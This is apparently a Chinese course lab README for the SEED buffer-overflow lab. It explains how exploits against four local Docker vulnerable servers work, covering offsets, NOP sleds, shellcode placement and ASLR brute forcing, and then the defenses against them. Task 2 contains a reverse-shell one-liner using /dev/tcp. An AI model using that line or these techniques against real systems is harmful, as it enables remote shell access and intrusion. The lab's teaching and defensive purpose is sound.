# Lab 07 — Buffer Overflow (缓冲区溢出)

> 课程实验 07 · SEED Labs Buffer Overflow
> 环境：SEED Ubuntu 20.04 x86 虚拟机 + Docker 四台漏洞服务器（`10.9.0.5`–`10.9.0.8`），关闭 ASLR。

## 实验目标

- 理解栈缓冲区溢出的成因：数据写入越过缓冲区边界，覆盖保存的 `ebp`/返回地址；
- 针对四个不同难度的漏洞服务器编写 exploit，最终获得 root shell；
- 掌握返回地址计算、NOP sled、shellcode 布局、`0x00` 字节规避；
- 观察 ASLR 对漏洞利用的影响，并尝试暴力破解；
- 评估 StackGuard、NX、ASLR 等防护机制的效果。

## 实验环境

| 项目 | 配置 |
|------|------|
| 虚拟机 | SEED Ubuntu 20.04（x86_64），登录用户 `seed/dees` |
| 容器 | 4 台漏洞服务器，由 `Labsetup.zip` 的 `docker-compose.yml` 启动 |
| 攻击机 | VM 本身，在容器网络中为 `10.9.0.1` |
| 反向 shell 监听 | VM 上 `nc -nv -l 9090` |
| 编译 | `gcc -m32` / `gcc -m64`，关闭 PIE、关闭栈保护（按实验 Makefile） |
| 关键设置 | `sudo sysctl -w kernel.randomize_va_space=0` 关闭 ASLR |

服务器参数（以实验包 `Makefile` 为准）：

| 服务器 | 位数 | `BUF_SIZE` | 容器 IP | 特点 |
|--------|------|------------|---------|------|
| L1 | 32 位 | 100 | `10.9.0.5` | 同时打印 buffer 与 ebp 地址 |
| L2 | 32 位 | 180 | `10.9.0.6` | 只打印 buffer 地址，`BUF_SIZE` 未知（范围 100–200） |
| L3 | 64 位 | 200 | `10.9.0.7` | 64 位地址，高 2 字节为 `0x00` |
| L4 | 64 位 | 80 | `10.9.0.8` | 缓冲区很小，shellcode 放不下 |

启动方式：

```bash
cd ~/Labsetup
dcbuild
dcup
dockps
```

获取地址：

```bash
echo hello | nc 10.9.0.5 9090
```

> `nc` 发完不会半关闭连接，服务端 `fread` 会等待 517 字节或连接关闭，因此容器窗口可能只显示前两行；在 `nc` 端按 `Ctrl+C` 后才会补出 `Input size`、`Buffer's address`、`Frame Pointer`、`Returned Properly` 等信息。

## 关键文件

| 文件 | 对应任务 | 说明 |
|------|----------|------|
| [`code/exploit_L1.py`](code/exploit_L1.py) | 任务 2（L1） | 32 位；`offset=(ebp-buf)+4`；shellcode 放末尾，NOP sled 中选不含 `0x00` 的返回地址 |
| [`code/exploit_L2.py`](code/exploit_L2.py) | 任务 3（L2） | 32 位；`BUF_SIZE` 未知，在 `[100,216)` 每个 4 字节槽都写入同一返回地址，命中真实返回地址槽 |
| [`code/exploit_L3.py`](code/exploit_L3.py) | 任务 4（L3） | 64 位；`offset=(rbp-buf)+8`；shellcode 放最前，利用 `strcpy` 遇 `0x00` 停止的特性只覆盖低 6 字节地址 |
| [`code/exploit_L4.py`](code/exploit_L4.py) | 任务 5（L4） | 64 位小缓冲区；28 字节精简 shellcode，命令字符串用 `#` 注释吸收截断残留 |
| [`docs/Buffer_Overflow_Server.pdf`](docs/Buffer_Overflow_Server.pdf) | — | SEED 官方 Buffer Overflow Server Lab（英文） |
| [`docs/缓冲区溢出攻击实验.pdf`](docs/缓冲区溢出攻击实验.pdf) | — | SEED 缓冲区溢出实验（中文） |
| [`docs/实验要求-7--缓冲区溢出攻击实验.docx`](docs/实验要求-7--缓冲区溢出攻击实验.docx) | — | 课程实验要求 |
| [`docs/setup/Labsetup.zip`](docs/setup/Labsetup.zip) | — | x86 版四台漏洞服务器环境 |
| [`docs/setup/Labsetup-arm.zip`](docs/setup/Labsetup-arm.zip) | — | ARM/Apple Silicon 版（本实验未使用） |

## 实验内容与结果

### 任务 1：测试 shellcode

先用实验提供的 shellcode 执行一条无害命令，确认 shellcode 能正常运行；再把命令改为删除 `/tmp/deleteme.txt`，验证文件确实被删除。

### 任务 2：L1（32 位，已知 buffer 与 ebp）

- 从服务器输出读取 `Buffer's address`（记为 B）和 `Frame Pointer`（记为 E）；
- 返回地址槽在 payload 中的偏移：`offset = (E - B) + 4`；
- shellcode 放在 payload 末尾，前面填 NOP（`0x90`）形成雪橇；
- 返回地址指向 B 加上一个落在 NOP 雪橇内的偏移，且地址的 4 个字节都不能含 `0x00`；
- 先用 `touch /tmp/...` 验证命令执行，再换成反向 shell：

```bash
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

在 VM 上 `nc -nv -l 9090` 监听，成功后在监听端执行 `id`、`ip addr` 验证拿到的是容器内 root shell。

### 任务 3：L2（32 位，只知 buffer 地址）

- 服务器只打印 buffer 地址 B，不打印 ebp，`BUF_SIZE` 也未知（只知道范围 100–200）；
- 32 位 `ebp` 按 4 字节对齐，因此返回地址槽偏移 `d=(E-B)+4` 也按 4 字节对齐，范围约 `[104,212]`；
- 在 `[100,216)` 内每个 4 字节对齐位置都写入同一个返回地址。无论真实 `d` 是多少，总有一个槽被正确覆盖；
- 返回地址指向 payload 偏移 300 处（喷洒区之后、shellcode 之前的纯 NOP 区），不能指向喷洒区，否则 CPU 会把地址字节当指令执行；
- shellcode 仍放末尾（偏移 381 起），使用反向 shell 版本。

### 任务 4：L3（64 位）

- 64 位地址形如 `0x00007fff........`，最高 2 字节是 `0x00`；`strcpy` 遇到 `0x00` 就停止；
- 返回地址槽里原本的值也是 64 位地址，高 2 字节本来就是 `0x00`；
- 因此只需覆盖槽的低 6 字节：把完整 8 字节地址写在 `offset` 处，`strcpy` 复制到第 7 字节（`0x00`）自然停止，低 6 字节 + 槽里原有的高 2 字节 `0x00` 拼出完整地址；
- 由于复制在 `offset+6` 停止，`offset` 之后的内容不会被复制，所以 **shellcode 必须放在 `offset` 之前**（本方案放在 payload 最开头），返回地址直接指向 buffer 首地址；
- `offset = (rbp - buf) + 8`。

### 任务 5：L4（64 位，小缓冲区）

- `BUF_SIZE=80`，`d=(R-B)+8≈88–104`，而完整 shellcode 约 165 字节，放不进返回地址槽之前；
- 又因为 `strcpy` 在地址的 `0x00` 处停止，槽之后的内容也复制不进去；
- 关键观察：payload 中第一个 `0x00` 必须恰好出现在 `offset+6`（地址低 6 字节写完处），实际复制进栈的是 payload 的前 `d+6` 字节；
- 截断点落在 shellcode 的命令字符串中，于是把命令设计成 `bash#` + 空格：截断后的残留（地址字节、`0x00`）都落在 `#` 注释之后，bash 仍执行开头的 `bash`，得到一个从 socket 读命令的 root bash；
- 再手动把反向 shell 命令“打”给这个 bash。

### 任务 6：ASLR 暴力破解

- 关闭 ASLR 时，每次连接打印的地址都一样（只在容器重启时变化）；打开 ASLR 后每次连接地址随机；
- 用循环脚本反复运行 exploit，利用 `fork` 后地址空间布局相对稳定的特点，在大量尝试中命中；
- 实测在 ASLR 开启时仍可通过暴力破解获得 shell，说明 ASLR 提高成本但不能替代其它防护。

### 任务 7：防护机制

| 防护 | 原理 | 实验观察 |
|------|------|----------|
| StackGuard / 栈保护 | 在返回地址前放 canary，函数返回前检查 | 溢出覆盖 canary 时程序 `*** stack smashing detected ***` 终止 |
| NX / 不可执行栈 | 栈页标记为不可执行 | 返回地址跳到栈上 shellcode 时触发 SIGSEGV |
| ASLR | 随机化栈、堆、库基址 | 地址每次变化，需暴力破解或信息泄露 |

## 踩坑与经验

1. **`dcup` 报 `Address already in use`**：旧实验容器或 Docker 网络占用了 `10.9.0.0/24`。处理：`dcdown` → `docker rm -f $(docker ps -aq)` → `docker network rm <旧网络>` → `dcup`。容器重建后 IP 会变，需要重新记录。
2. **地址填反**：`Buffer's address` 对应 `bufaddr`，`Frame Pointer` 对应 `ebpaddr`。L1 的 `offset` 恒为 `(ebp-buf)+4`；填反会得到负偏移，Python 负切片会把地址写到 payload 末尾，砸坏 shellcode。
3. **`ret` 含 `0x00`**：`0xffffd0e8` 这类地址含 `0x00` 时，`strcpy` 会截断。不要重启容器，在 NOP 雪橇范围内换一个不含 `0x00` 的偏移即可。
4. **L3/L4 的 shellcode 位置**：64 位地址含 `0x00`，`strcpy` 在地址处停止，因此 shellcode 必须放在返回地址槽之前；L3 放最前，L4 用精简 shellcode + `#` 注释吸收残留。
5. **`nc` 不半关闭**：`echo hello | nc ...` 后容器窗口只显示前两行是正常现象，按 `Ctrl+C` 才会补出地址信息。

## 防御与思考

- 使用安全函数（`strncpy`、`snprintf`）并严格检查长度；
- 编译时开启栈保护（`-fstack-protector-strong`）、NX、PIE/ASLR；
- 对高风险服务启用 RELRO、CET/Shadow Stack 等现代缓解；
- 最小权限运行服务，避免漏洞直接导致 root；
- 本实验的 exploit 仅针对课程提供的漏洞程序，返回地址、偏移、shellcode 均为实验环境专用。

## 安全说明

本实验在 SEED Ubuntu 20.04 虚拟机的 Docker 内网中完成，四台漏洞服务器均为课程提供的本地容器，未对任何真实服务或第三方主机进行溢出攻击。
